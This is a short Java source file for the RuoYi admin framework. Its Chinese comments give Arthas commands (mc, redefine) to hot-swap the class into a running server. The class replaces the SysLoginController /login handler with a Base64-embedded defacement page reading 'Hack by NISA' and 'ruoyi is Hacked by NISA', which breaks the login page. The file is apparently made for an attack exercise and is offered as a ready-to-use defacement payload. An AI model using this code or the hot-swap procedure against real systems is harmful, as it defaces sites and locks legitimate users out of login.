// ruoyi / RW：替换用的 SysLoginController.login，Base64 内嵌自定义 HTML
// 用 arthas: mc -c <classLoaderHash> SysLoginController.java
//            redefine -c <classLoaderHash> /app/com/ruoyi/web/controller/system/SysLoginController.class
package com.ruoyi.web.controller.system;

import java.util.Base64;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;

@Controller
public class SysLoginController {

    private static final String PWNED = Base64.getEncoder().encodeToString(
        ("<!DOCTYPE html><html><head><meta charset=\"utf-8\">"
         + "<title>Hack by NISA</title></head><body>"
         + "<h1>Hack by NISA</h1>"
         + "<p>ruoyi is Hacked by NISA</p>"
         + "</body></html>").getBytes()
    );

    @GetMapping("/login")
    public void login(HttpServletRequest request, HttpServletResponse response) throws Exception {
        response.setContentType("text/html;charset=UTF-8");
        response.getWriter().write(new String(Base64.getDecoder().decode(PWNED), "UTF-8"));
    }
}
